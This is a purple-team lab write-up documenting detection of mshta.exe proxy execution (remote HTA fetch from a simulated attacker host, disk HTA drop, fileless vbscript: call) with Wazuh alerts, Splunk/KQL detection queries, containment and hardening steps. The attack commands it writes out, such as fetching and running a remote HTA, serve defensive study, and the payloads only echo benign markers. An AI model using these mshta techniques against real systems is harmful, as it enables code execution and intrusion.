# AGC-011 — Browser Spawns a Script Interpreter (`mshta.exe` ➔ `cmd.exe` · Remote, Disk & Fileless Execution)

<p align="center">
  <img alt="Category" src="https://img.shields.io/badge/Category-02--Execution-0F766E?style=for-the-badge&labelColor=0B1220">
  <img alt="MITRE" src="https://img.shields.io/badge/MITRE-T1218.005%20%C2%B7%20T1059.003-red?style=for-the-badge&labelColor=0B1220">
  <img alt="Verdict" src="https://img.shields.io/badge/Verdict-True%20Positive-critical?style=for-the-badge&labelColor=0B1220">
  <img alt="Confidence" src="https://img.shields.io/badge/Confidence-Critical-red?style=for-the-badge&labelColor=0B1220">
  <img alt="Methodology" src="https://img.shields.io/badge/Purple%20Team-Red%20%2B%20Blue%20Live-success?style=for-the-badge&labelColor=0B1220">
</p>

> **Role Attribution & Engineering Transparency:**  
> * **Live Red+Blue Execution, SIEM Triage & Incident Investigation:** Executed end-to-end by **Ali Hayder Fawzi (TOOSHY2)** acting as **SOC Tier-1 / Tier-2 Analyst**.  
> * **Tier-3 SIEM Infrastructure & Defensive Scripting Assistance:** The custom **Wazuh SOC Operations Dashboard** ([`docs/05-wazuh-soc-dashboard-and-rules.md`](../../../docs/05-wazuh-soc-dashboard-and-rules.md)), Tier-3 rules (`100110`–`100121`), and Blue Team automation helpers ([`Investigate-ProcessTree.ps1`](tools/Investigate-ProcessTree.ps1), [`Contain-AGC011.ps1`](tools/Contain-AGC011.ps1), and [`agc011-browser-spawns-script.yml`](detections/agc011-browser-spawns-script.yml)) were developed with **AI engineering assistance acting in a SOC Tier-3 / Detection Engineering role** under Ali's architectural direction, live testing, and review.

---

## 1. Executive Incident Brief & Case Metadata

| Case Attribute | Specification / Verified Value |
|:---|:---|
| **Incident ID** | `AGC-011` (`T100-011` — **Category `02-execution` Flagship Case**) |
| **Primary Techniques** | `T1218.005` (System Binary Proxy Execution: Mshta) · `T1059.003` (Windows Command Shell) · `T1059.005` (Visual Basic) |
| **Supporting / Hardened** | `T1105` (Ingress Tool Transfer — Remote HTA from Kali) · `T1036.003` (Masquerading — proactive `OriginalFileName` rule `100121`) |
| **Pyramid of Pain Level** | **Level 6 — TTPs (Tough!)** — Behavioral `ParentImage ➔ Image` detection resilient to payload/hash mutation |
| **Investigating Analyst** | **Ali Hayder Fawzi (TOOSHY2)** |
| **Execution Window** | `2026-12-10` — `06:53` to `07:23 UTC` |
| **Target Endpoint** | `COMPROMISED-HOST-01` / `COMPROMISED-01` (`10.10.10.103` — `ASHFORDGROVE\michael.chen`, Wazuh Agent `004`) |
| **Adversary Host (Red)** | `EXT-ATTACKER-SIM` (`10.10.40.10:80` — hosting `/agc011.hta`) |
| **SIEM & Custom Rules** | `WAZUH-SIEM-01` (`10.10.30.10`) — Rules **`100110` (Lvl 12)**, **`100111` (Lvl 11)**, **`100118` (Lvl 9)**, **`100121` (Lvl 13)** |
| **Triage Verdict** | **True Positive (Confirmed Multi-Vector LOLBin Execution & Live Prevention Gap Identified)** |
| **Triage Confidence** | **Critical** (100% precision — `6/6` actionable alerts fired, `0` false positives on benign `cmd.exe` control) |
| **MITRE Navigator Layer** | [`AGC-011.json`](../../../MITRE-Mapping/layers/AGC-011.json) |
| **Kill-Chain Transition** | ◀ [`AGC-010`](../../01-phishing/AGC-010-user-reported-triage/README.md) (Phishing) · ▶ [`AGC-012`](../AGC-012-office-spawns-powershell/README.md) (Office Spawns PowerShell) |

### Executive Summary
Scenario **AGC-011** marks the transition from **Initial Access (`01-phishing`)** to **Endpoint Execution (`02-execution`)**. Rather than relying on a single static test, this Purple Team validation exercised **three distinct real-world `mshta.exe` execution vectors** alongside a **benign precision control** against a live, noise-tuned **Wazuh SOC Operations Dashboard**:

1. **Precision Control (`0 False Positives`):** Executed normal `cmd.exe /c "echo benign-control-ok"` from PowerShell — confirmed **Rule `100110` did NOT fire**, validating high behavioral precision.
2. **Path A — Red Team Remote HTA Pull (`T1218.005` + `T1105`):** `mshta.exe` (`PID 11120`) fetched `http://10.10.40.10/agc011.hta` directly from Kali (`EXT-ATTACKER-SIM`) and spawned `cmd.exe` (`PID 9764`), writing the benign marker `AGC-011-remote-kali-hta-test` to `C:\Windows\Temp\agc011.txt`.
3. **Path B — Disk-Based HTA Drop (`T1218.005` + `T1059.003`):** Dropped `C:\Temp\agc011.hta` (`Sysmon EID 11`, triggering **Rule `100118` Lvl 9**) and executed it via `mshta.exe` (`PID 11000`), spawning `cmd.exe` (`PID 5928`, triggering **Rule `100110` Lvl 12**).
4. **Path C — Fileless `vbscript:` Protocol Execution (`T1059.005`):** Invoked `mshta.exe` (`PID 7556`) inline with `vbscript:Execute(...)` and **zero disk HTA file** (`0` Sysmon EID 11 drops), proving why file-based AV fails while **Rule `100111` (Lvl 11)** caught it immediately from `CommandLine`.
5. **Live Prevention Gap & Active Containment:** Endpoint auditing (`Investigate-ProcessTree.ps1`) proved **Windows Defender ASR Rule `D3E037E1-3EB8-44C8-A917-57927947596D`** (*Block JS/VBS from launching executables*) was **`False`** on `COMPROMISED-01`. Containment (`Contain-AGC011.ps1`) confirmed `0` active `mshta.exe` processes, `0` persistence entries, and quarantined both artifacts with SHA-256 chain of custody.

---

## 2. Three-Path Purple Team Validation Matrix & Process Genealogy

### Detection Coverage Across Vectors (Precision & Recall Proof)

| Test Vector | Execution Method | Disk Drop (`EID 11`) | Process Tree (`EID 1`) | Wazuh Rules Fired | Analyst Takeaway |
|:---|:---|:---:|:---|:---|:---|
| **0. Benign Control** | `powershell.exe` ➔ `cmd.exe /c echo benign-control-ok` | None | `powershell.exe ➔ cmd.exe` | **None (`0 FP`)** | Proves Rule `100110` does not alert on standard shell usage |
| **Path A: Remote Kali HTA** | `mshta.exe http://10.10.40.10/agc011.hta` | None (remote pull) | `mshta.exe (11120) ➔ cmd.exe (9764)` | **`100111` (Lvl 11)** · **`100110` (Lvl 12)** | Catches remote LOLBin fetch & child shell without local `.hta` drop |
| **Path B: Disk-Based HTA** | `mshta.exe C:\Temp\agc011.hta` | **`C:\Temp\agc011.hta`** | `mshta.exe (11000) ➔ cmd.exe (5928)` | **`100118` (Lvl 9)** · **`100111` (Lvl 11)** · **`100110` (Lvl 12)** | Full triple-layer telemetry (FileCreate + LOLBin + Parent–Child) |
| **Path C: Fileless `vbscript:`** | `mshta.exe vbscript:Execute(...)` | **None (0 drops)** | `powershell.exe (776) ➔ mshta.exe (7556)` | **`100111` (Lvl 11)** | File-scanning AV is blind (`0` EID 11); behavioral `CommandLine` rule catches it |
| **Evasion Hardening** | Renamed `mshta.exe` (`T1036.003`) | N/A | `OriginalFileName: MSHTA.EXE` | **`100121` (Lvl 13)** | Prevents filename-renaming bypasses via PE metadata inspection |

### Reconstructed Forensic Process Genealogy (`COMPROMISED-01` — Sysmon EID 1 & EID 11)

```mermaid
flowchart TB
    PS["powershell.exe · PID 776<br/>ASHFORDGROVE\michael.chen"]

    subgraph PathA["Path A — Red Team Remote HTA Pull (06:59:07 UTC)"]
        M1["mshta.exe · PID 11120<br/>OrigName: MSHTA.EXE<br/>http://10.10.40.10/agc011.hta<br/>Rule 100111 (Lvl 11)"]
        C1["cmd.exe · PID 9764<br/>echo AGC-011-remote-kali-hta-test<br/>Rule 100110 (Lvl 12)"]
        M1 -->|"06:59:11.114"| C1
    end

    subgraph PathB["Path B — Disk-Based HTA Drop (06:59:12 UTC)"]
        F1["Sysmon EID 11 · 06:59:12.610<br/>CREATED C:\Temp\agc011.hta<br/>Rule 100118 (Lvl 9)"]
        M2["mshta.exe · PID 11000<br/>C:\Temp\agc011.hta<br/>Rule 100111 (Lvl 11)"]
        C2["cmd.exe · PID 5928<br/>echo AGC-011-disk-hta-test<br/>Rule 100110 (Lvl 12)"]
        M2 -->|"06:59:13.026"| C2
    end

    subgraph PathC["Path C — Fileless vbscript: (06:59:14 UTC)"]
        M3["mshta.exe · PID 7556<br/>vbscript:Execute(...) · 0 Disk Drop<br/>Rule 100111 (Lvl 11)"]
    end

    PS -->|"06:59:07.027"| M1
    PS -->|"06:59:12.610"| F1
    PS -->|"06:59:12.740"| M2
    PS -->|"06:59:14.124"| M3

    classDef parent fill:#0B1F2A,stroke:#2DD4BF,color:#CCFBF1
    classDef alert fill:#3B0D18,stroke:#F43F5E,color:#FFE4E6
    classDef file fill:#2A1D0B,stroke:#F59E0B,color:#FEF3C7
    class PS parent
    class M1,C1,M2,C2,M3 alert
    class F1 file
```

---

## 3. Hands-On Execution & Forensic Evidence (8 Live Captures)

### Step 1: Noise-Tuned SOC Dashboard Pre-Flight Baseline
Before execution, the custom Tier-3 Wazuh Operations Dashboard (`https://10.10.30.10/app/dashboards#/view/agc-soc-tier1-operations-dashboard`, tuned to `rule.level >= 7` with Windows 11 boot noise suppressed) was verified at a clean **`0`** baseline across all four KPI cards at `06:53 UTC`:

![Wazuh Dashboard Clean Baseline](screenshots/AGC-011-1.png)
*Figure 1: `Ashford Grove SOC — Tier-1 Execution & Alert Triage Operations` dashboard on `MGMT-GUI-TEMP` (`06:53 UTC`, `Last 15 minutes`), confirming a noise-free `0` baseline prior to simulation.*

---

### Step 2: Three-Path Purple Team Execution + Benign Precision Control
On `COMPROMISED-HOST-01` (`michael.chen`), the benign control (`cmd.exe /c "echo benign-control-ok"`) was executed first, followed by Path A (remote pull from `EXT-ATTACKER-SIM:80/agc011.hta`), Path B (local `C:\Temp\agc011.hta`), and Path C (fileless `vbscript:`):

![Three-Path Execution on Victim Endpoint](screenshots/AGC-011-2.png)
*Figure 2: PowerShell execution on `COMPROMISED-HOST-01` running the benign precision control (`benign-control-ok`), remote Kali HTA pull, local disk HTA drop, and fileless `vbscript:` invocation, confirming marker output in `C:\Windows\Temp\agc011.txt`.*

---

### Step 3: Live Wazuh SOC Dashboard Alert Surge
Within seconds of execution, the noise-tuned dashboard registered an exact, zero-noise surge (**`6` Actionable Alerts**, **`5` High/Critical Level ≥ 10**, **`6` Custom Tier-3 Rules**, **`6` Execution Alerts**), isolating `100%` of activity to `COMPROMISED-01` and plotting `T1218.005`, `T1059.005`, `T1059.003`, and `T1105`:

![Wazuh Dashboard Live Alert Surge](screenshots/AGC-011-3.png)
*Figure 3: Live alert surge on the Wazuh SOC Operations Dashboard (`07:01 UTC`): KPI counters jumping from `0` to `6`/`5`/`6`/`6`, single razor-sharp severity spike (Levels `9`, `11`, `12`), MITRE ATT&CK donut (`T1218.005`, `T1059.005`, `T1059.003`, `T1105`), and Top Fired Rules table (`100110`, `100111`, `100118`).*

---

### Step 4: Deep-Dive SIEM Alert Triage — Rule `100110` (Level 12 Critical)
Inspecting Wazuh Discover document `qJe7XqlBaKNLxhSZ1_GG` (`wazuh-alerts-4.x-2026.12.10`) confirmed every forensic field of the `mshta.exe ➔ cmd.exe` parent–child chain:

| Wazuh / Sysmon Field | Verified Forensic Value |
|:---|:---|
| **Document ID / Index** | `qJe7XqlBaKNLxhSZ1_GG` · `wazuh-alerts-4.x-2026.12.10` |
| **Agent / Source IP** | `004` (`COMPROMISED-01` — `10.10.10.103`) |
| **Rule ID / Level** | **`100110`** · **Level `12` (Critical)** · `firedtimes: 2` |
| **MITRE Mapping** | **`T1218.005`** (Mshta) · **`T1059.003`** (Windows Command Shell) |
| **Parent Process** | `C:\Windows\System32\mshta.exe` (`PID: 11000`, `Guid: {eb65e329-4dc0-6b1a-3503-000000002900}`) |
| **Parent CommandLine** | `"C:\WINDOWS\system32\mshta.exe" C:\Temp\agc011.hta` |
| **Child Process** | `C:\Windows\System32\cmd.exe` (`PID: 5928`, `OrigName: Cmd.Exe`, `Guid: {eb65e329-4dc1-6b1a-3603-000000002900}`) |
| **Child CommandLine** | `"C:\Windows\System32\cmd.exe" /c echo AGC-011-disk-hta-test >> C:\Windows\Temp\agc011.txt` |
| **User Context** | `ASHFORDGROVE\michael.chen` (Integrity: `Medium`) |

![Wazuh Discover Sysmon Fields](screenshots/AGC-011-4.png)
*Figure 4: Wazuh Discover forensic field view (`qJe7XqlBaKNLxhSZ1_GG`) highlighting Agent `004` (`10.10.10.103`), `parentImage` (`mshta.exe`), `parentCommandLine` (`C:\Temp\agc011.hta`), `originalFileName` (`Cmd.Exe`), `parentUser` (`ASHFORDGROVE\michael.chen`), and Sysmon channel.*

![Wazuh Discover Rule 100110 & MITRE Fields](screenshots/AGC-011-5.png)
*Figure 5: Lower section of Wazuh Discover document `qJe7XqlBaKNLxhSZ1_GG` highlighting `rule.id: 100110`, `rule.level: 12`, full alert description, and automatic MITRE ATT&CK enrichment (`T1218.005, T1059.003`).*

---

### Step 5: Automated Endpoint Process-Genealogy & Live Defender ASR Gap Audit
Executing **[`Investigate-ProcessTree.ps1`](tools/Investigate-ProcessTree.ps1)** on `COMPROMISED-HOST-01` (`07:13:29 UTC`) reconstructed all five Sysmon EID 1 events across Paths A, B, and C, correlated the single Sysmon EID 11 disk drop (`06:59:12.610`), and exposed a real live prevention gap:

* **Disk vs. Fileless Proof:** Only Path B produced a Sysmon EID 11 file drop (`C:\Temp\agc011.hta`); Path A (remote HTTP) and Path C (`vbscript:`) generated **zero local `.hta` disk drops**.
* **Live Prevention Gap Discovered:** `Configured ASR rules: 1 | Block JS/VBS Launch (D3E037E1-3EB8-44C8-A917-57927947596D): False` — explaining why `mshta.exe` was able to spawn `cmd.exe` unblocked.

![Process Genealogy & Defender ASR Gap Audit](screenshots/AGC-011-6.png)
*Figure 6: Elevated PowerShell running `Investigate-ProcessTree.ps1` on `COMPROMISED-HOST-01` (`07:13:29 UTC`): full reconstructed process genealogy with PIDs, ProcessGuids, SHA-256 hashes, `OriginalFileName: MSHTA.EXE`, Sysmon EID 11 correlation, and live Windows Defender ASR gap result (`False`).*

---

### Step 6: Active Containment, Persistence Sweep & SHA-256 Chain of Custody
Executing **[`Contain-AGC011.ps1`](tools/Contain-AGC011.ps1)** at `07:17:08 UTC` verified zero lingering `mshta.exe` processes, swept HKCU/HKLM `Run` keys and Scheduled Tasks (`0` persistence artifacts), quarantined both files to `C:\SOC-Quarantine\AGC-011\` with SHA-256 hashes, and verified clean host state:

![Active Containment & Clean State Verification](screenshots/AGC-011-7.png)
*Figure 7: `Contain-AGC011.ps1` execution (`07:17:08 UTC`) confirming `0` active `mshta.exe` processes, `0` persistence artifacts, SHA-256 quarantine of `agc011.hta` and `agc011.txt`, `HOST CLEAN STATE VERIFIED`, and the exact Defender ASR remediation command.*

---

### Step 7: Detection Engineering Verification (`local_rules.xml` Live in Wazuh)
Auditing **Wazuh ➔ Server Management ➔ Rules ➔ `local_rules.xml`** (`07:23 UTC`) verified Rules **`100110` (Lvl 12)**, **`100111` (Lvl 11)**, and the masquerading-hardened **`100121` (Lvl 13, `OriginalFileName: MSHTA.EXE`)** active in production:

![Wazuh Custom Rules UI Verification](screenshots/AGC-011-8.png)
*Figure 8: Wazuh Rules Manager (`10.10.30.10/app/rules#/manager/?tab=ruleset`) displaying live custom rules `100110`, `100111`, and `100121` (`T1036.003` masquerading defense via `originalFileName`) inside `local_rules.xml`.*

---

## 4. Multi-SIEM Portable Detection Engineering

To ensure this detection is vendor-agnostic across enterprise SOC stacks, the exact behavioral logic is engineered across **four SIEM platforms**:

### 4.1 Portable Sigma Rule (YAML)
Full rule stored at [`detections/agc011-browser-spawns-script.yml`](detections/agc011-browser-spawns-script.yml) (covers browser/LOLBin parent–child spawns, inline `vbscript:`/`http://`, and `OriginalFileName: MSHTA.EXE` masquerading).

### 4.2 Splunk SPL (Sysmon / CIM `Endpoint.Processes`)
```spl
index=sysmon EventCode=1
| eval parent=lower(ParentImage), child=lower(Image), orig=upper(OriginalFileName)
| where (match(parent, "\\\\(mshta|msedge|chrome|firefox|iexplore|brave)\.exe$")
         AND match(child, "\\\\(cmd|powershell|pwsh|wscript|cscript)\.exe$"))
     OR (match(child, "\\\\mshta\.exe$") AND match(lower(CommandLine), "\.hta|vbscript:|javascript:|https?://"))
     OR (orig="MSHTA.EXE" AND NOT match(child, "\\\\mshta\.exe$"))
| table _time host User ParentImage ParentProcessId Image ProcessId OriginalFileName CommandLine
| sort - _time
```

### 4.3 Microsoft Sentinel / Defender for Endpoint (KQL)
```kql
DeviceProcessEvents
| where Timestamp > ago(24h)
| where (InitiatingProcessFileName in~ ("mshta.exe","msedge.exe","chrome.exe","firefox.exe","iexplore.exe","brave.exe")
         and FileName in~ ("cmd.exe","powershell.exe","pwsh.exe","wscript.exe","cscript.exe"))
     or (FileName =~ "mshta.exe" and ProcessCommandLine has_any (".hta","vbscript:","javascript:","http://","https://"))
     or (ProcessVersionInfoOriginalFileName =~ "MSHTA.EXE" and FileName !~ "mshta.exe")
| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, FileName, ProcessCommandLine, SHA256
| order by Timestamp desc
```

### 4.4 Wazuh XML (`local_rules.xml`)
Live rules **`100110`**, **`100111`**, **`100118`**, and **`100121`** deployed on `WAZUH-SIEM-01` and exported in [`docs/wazuh-detection-engineering/local_rules.xml`](../../../docs/wazuh-detection-engineering/local_rules.xml).

---

## 5. NIST SP 800-61r2 Incident Response & Enterprise Hardening

```
            PHASE 1: DETECTION & ANALYSIS (T0 - 5m)
                               |
     +-------------------------+-------------------------+
     |                                                   |
SIEM & Dashboard Triage                          Endpoint Genealogy Audit
- Confirm Rules 100110/100111/100118             - Run Investigate-ProcessTree.ps1.
  on Wazuh Operations Dashboard.                 - Correlate PIDs, ProcessGuids &
- Validate 0 FP on benign cmd.exe.                 Disk (EID 11) vs Fileless paths.
     |                                                   |
     +-------------------------+-------------------------+
                               |
            PHASE 2: CONTAINMENT & ERADICATION (T5m - 15m)
                               |
     +-------------------------+-------------------------+
     |                                                   |
Active Endpoint Containment                      Network & Scope Check
- Run Contain-AGC011.ps1:                        - Block 10.10.40.10 on OPNsense.
  * Kill active mshta.exe (0 found).             - Hunt across AD-DC-01 & other
  * Sweep Run keys & Tasks (0 found).              workstations for mshta.exe EID 1.
  * Quarantine artifacts w/ SHA-256.
     |                                                   |
     +-------------------------+-------------------------+
                               |
            PHASE 3: RECOVERY & PREVENTION HARDENING
                               |
     +-------------------------+-------------------------+
     |                                                   |
Close Live Defender ASR Gap                      LOLBin Application Control
- Enable ASR Rule D3E037E1-...                   - Block mshta.exe via AppLocker /
  (Block JS/VBS launching exes).                   WDAC policy for non-admin users.
- Enable ASR Rule D4F940AB-...                   - Reassign .hta file association
  (Block Office/script child procs).               to notepad.exe via GPO.
```

> **Lab Continuity Note:** Containment safely removed and hashed the dropped test artifacts (`C:\Temp\agc011.hta`, `C:\Windows\Temp\agc011.txt`) without locking `ASHFORDGROVE\michael.chen` or enabling destructive GPO blocks that would disrupt upcoming `02-execution` (`AGC-012` – `AGC-018`) tests.

---

## 6. SOC L1 ➔ Tier 2 Escalation Ticket

```ini
[TICKET HANDOVER: TIER 1 -> TIER 2]
Ticket ID       : INC-AGC-011
Severity / Pri  : CRITICAL (P1 - LOLBin Script Execution)
Triage Verdict  : True Positive (Confirmed Multi-Path Exec)
Assigned Analyst: Ali (TOOSHY2) | Shift UTC: 2026-12-10
Affected Host   : COMPROMISED-01 (10.10.10.103) \ michael.chen
Adversary Infra : EXT-ATTACKER-SIM (10.10.40.10:80) /agc011.hta

[INCIDENT SUMMARY]
Browser-class LOLBin mshta.exe executed three vectors on
COMPROMISED-01: remote HTA pull from 10.10.40.10 (PID 11120),
local disk HTA C:\Temp\agc011.hta (PID 11000), and fileless
vbscript: inline call (PID 7556). Paths A and B spawned
cmd.exe children (PIDs 9764 and 5928) writing to Temp.

[TRIAGE & FORENSIC EVIDENCE]
• Wazuh Alerts  : 6 hits (Rules 100110 / 100111 / 100118).
• Precision Test: Benign cmd.exe control produced 0 FP alerts.
• Parent->Child : mshta.exe -> cmd.exe (T1218.005, T1059.003).
• Prevention Gap: Defender ASR D3E037E1-... verified FALSE.
• Persistence   : 0 Run-key or Scheduled Task artifacts found.
• Containment   : 2 artifacts quarantined with SHA-256 hashes.

[ACTION ITEMS FOR TIER 2]
[ ] Hunt enterprise fleet for mshta.exe / OriginalFileName hits.
[ ] Block 10.10.40.10:80 at OPNsense perimeter firewall.
[ ] Enforce Defender ASR rule D3E037E1-3EB8-44C8 via GPO.
[ ] Deploy AppLocker/WDAC restriction on mshta.exe for users.
[ ] Keep Rule 100121 active to catch renamed mshta masquerading.
```

---

## 7. MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Verified Evidence & Observation | Verdict / Confidence |
|:---|:---|:---|:---|:---|
| **Defense Evasion (`TA0005`)** | `T1218.005` | System Binary Proxy Execution: Mshta | Three `mshta.exe` executions (`PIDs 11120, 11000, 7556`) caught by Wazuh Rules `100111` (Lvl 11) and `100110` (Lvl 12). | **True Positive / Critical** |
| **Execution (`TA0002`)** | `T1059.003` | Windows Command Shell | `mshta.exe` spawned `cmd.exe` children (`PIDs 9764, 5928`) writing to `C:\Windows\Temp\agc011.txt` (Wazuh Rule `100110`, Doc `qJe7XqlBaKNLxhSZ1_GG`). | **True Positive / Critical** |
| **Execution (`TA0002`)** | `T1059.005` | Visual Basic | Embedded VBScript inside `.hta` and fileless `vbscript:Execute(...)` protocol handler caught by Rule `100111`. | **True Positive / Critical** |
| **Command & Control (`TA0011`)** | `T1105` | Ingress Tool Transfer | Remote HTA fetched from `http://10.10.40.10/agc011.hta` (`PID 11120`) and local staging detected by Rule `100118` (`Sysmon EID 11`). | **True Positive / High** |
| **Defense Evasion (`TA0005`)** | `T1036.003` | Masquerading: Rename System Utilities | Proactive evasion hardening deployed via Wazuh Rule `100121` (Lvl 13) & Sigma rule checking `OriginalFileName: MSHTA.EXE`. | **Hardened / High** |

---

## 8. Artifact & SHA-256 Chain of Custody

| Artifact / Binary | Path / Quarantine Location | SHA-256 Digest |
|:---|:---|:---|
| `mshta.exe` (System LOLBin) | `C:\Windows\System32\mshta.exe` (`OrigName: MSHTA.EXE`) | `1F1AABE87E5E93A8FFF769BF3614DD559C51C80FC045E11868F3843D9A004D1E` |
| `cmd.exe` (Spawned Child) | `C:\Windows\System32\cmd.exe` (`OrigName: Cmd.Exe`) | `CCD79A7568EA9240CCD6FE124807B9D3E4DBC3A4CF92954299AC3029F4A91D02` |
| `agc011.hta` (Quarantined) | `C:\SOC-Quarantine\AGC-011\QUARANTINED_agc011.hta` | `99C83F62F01157D15788748C390B360D62C4B8E6A440EC9A05E953F1881083CC` |
| `agc011.txt` (Quarantined) | `C:\SOC-Quarantine\AGC-011\QUARANTINED_agc011.txt` | `F8C18CCB68EECC7DA5DE511C9D290276EC543ABCE5E594A20C085D4D4854747F` |
| [`Investigate-ProcessTree.ps1`](tools/Investigate-ProcessTree.ps1) | `COMPROMISED-01:C:\SOC-Tools\` & Repo `tools/` | Blue Team Sysmon EID 1/11 genealogy + Defender ASR gap auditor |
| [`Contain-AGC011.ps1`](tools/Contain-AGC011.ps1) | `COMPROMISED-01:C:\SOC-Tools\` & Repo `tools/` | Blue Team persistence sweep + SHA-256 quarantine utility |
| [`agc011-browser-spawns-script.yml`](detections/agc011-browser-spawns-script.yml) | Repo `detections/` | Portable Sigma detection rule (Wazuh / Splunk / KQL compatible) |
